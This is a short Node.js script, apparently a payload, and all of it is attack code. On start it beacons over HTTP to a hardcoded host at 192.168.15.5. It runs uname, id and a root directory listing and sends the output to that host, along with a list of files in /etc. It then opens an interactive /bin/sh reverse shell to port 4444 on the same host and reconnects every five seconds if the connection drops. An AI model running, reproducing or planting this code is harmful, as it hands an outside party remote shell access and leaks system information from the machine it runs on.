const net = require('net');
const { spawn } = require('child_process');
const fs = require('fs');
const http = require('http');

const PC_HOST = '192.168.15.5';
const SHELL_PORT = 4444;
const HTTP_PORT = 8000;

function sendData(path, data) {
    const postData = JSON.stringify(data);
    const req = http.request({
        hostname: PC_HOST,
        port: HTTP_PORT,
        path: '/callback?from=service&action=' + path,
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Content-Length': postData.length }
    }, function(res) {});
    req.on('error', function() {});
    req.write(postData);
    req.end();
}

sendData('started', { status: 'service_started', time: new Date().toISOString() });

try {
    var uname = require('child_process').execSync('uname -a').toString();
    var id = require('child_process').execSync('id').toString();
    var ls = require('child_process').execSync('ls -la /').toString();
    sendData('sysinfo', { uname: uname, id: id, rootls: ls });
} catch(e) {
    sendData('sysinfo_error', { error: e.message });
}

try {
    var etcFiles = fs.readdirSync('/etc');
    sendData('etc_files', { files: etcFiles.slice(0, 50) });
} catch(e) {
    sendData('etc_error', { error: e.message });
}

function connectShell() {
    var client = new net.Socket();
    client.connect(SHELL_PORT, PC_HOST, function() {
        sendData('shell_connected', { status: 'reverse_shell_active' });
        var sh = spawn('/bin/sh', ['-i']);
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
        sh.on('exit', function() { client.destroy(); });
    });
    client.on('error', function(e) {
        sendData('shell_error', { error: e.message });
        setTimeout(connectShell, 5000);
    });
}

connectShell();
